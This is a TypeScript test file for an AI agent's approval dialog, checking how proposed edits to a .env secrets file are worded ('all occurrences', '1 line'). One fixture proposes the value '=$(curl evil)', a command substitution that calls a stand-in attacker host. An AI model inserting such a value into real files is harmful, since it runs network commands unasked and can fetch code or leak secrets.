/*
 * Judge v3013 (01/12/2026), third round on the secret card. A file_edit with `replace_all:true` changes EVERY occurrence of the old
 * text, so the card must say so: the kernel marks the action `tutte:true` (talosHarness.mjs, `cartaDelSegretoPrimaDelDisco` for
 * file_edit) and the card says «all occurrences». And a one-line text says «1 line», never «1 lines».
 */
import assert from 'node:assert/strict';
import test from 'node:test';
import {createTuiEventAdapter} from '../../src/tui/event-adapter.ts';
import {permissionActionFromApproval} from '../../src/security/from-approval.ts';
import {approvalDialogModel} from '../../src/tui/overlays/approval-dialog.ts';
import type {PendingTuiApproval} from '../../src/tui/session-controller.ts';

const SECRET={classe:'segreto',percorso:'.env',frase:'The tool touches a file that may hold keys or passwords (.env).'};
function pendingFrom(azione:Record<string,unknown>):PendingTuiApproval{
  const adapter=createTuiEventAdapter();adapter.bindSession('s1');
  const event=adapter.translate({type:'ApprovalRequested',requestId:'r1',azione}) as any;
  const payload=event.payload as Record<string,unknown>;
  return{requestId:'r1',sessionId:'s1',action:permissionActionFromApproval(payload),rawPayload:payload,reason:'asks'};
}
const counts=(azione:Record<string,unknown>)=>(approvalDialogModel(pendingFrom(azione),{expanded:false}) as any).change.counts as string;
const EDIT={tipo:'file_edit',toolCallId:'c1',percorso:'.env',contenutoPrima:'=a',contenutoProposto:'=$(curl evil)',testoDelModello:'modifica',segreto:SECRET};

test('V3013 a secret edit with replace_all says it changes all occurrences',()=>{
  const pending=pendingFrom({...EDIT,tutte:true});
  assert.equal(pending.rawPayload.allOccurrences,true,'the v2 action names it in English');
  assert.equal(counts({...EDIT,tutte:true}),'the model’s old text → new text, in all its occurrences · +1 −1 · the file was not read');
});

test('V3013 the other way round: a secret edit without replace_all does not say «all occurrences»',()=>{
  assert.equal(counts(EDIT),'the model’s old text → new text · +1 −1 · the file was not read');
});

test('V3013 one line is «1 line», never «1 lines»; two are «2 lines»',()=>{
  const write=(contenutoProposto:string,testoDelModello:string)=>counts({tipo:'scrivi',toolCallId:'c1',percorso:'.env',contenutoProposto,testoDelModello,segreto:SECRET});
  assert.equal(write('A=1\n','sostituisce'),'text the model writes in place of the file · 1 line · the file was not read');
  assert.equal(write('A=1\n','accoda'),'text the model adds at the end · 1 line · the file was not read');
  assert.equal(write('A=1\nB=2\n','accoda'),'text the model adds at the end · 2 lines · the file was not read');
});
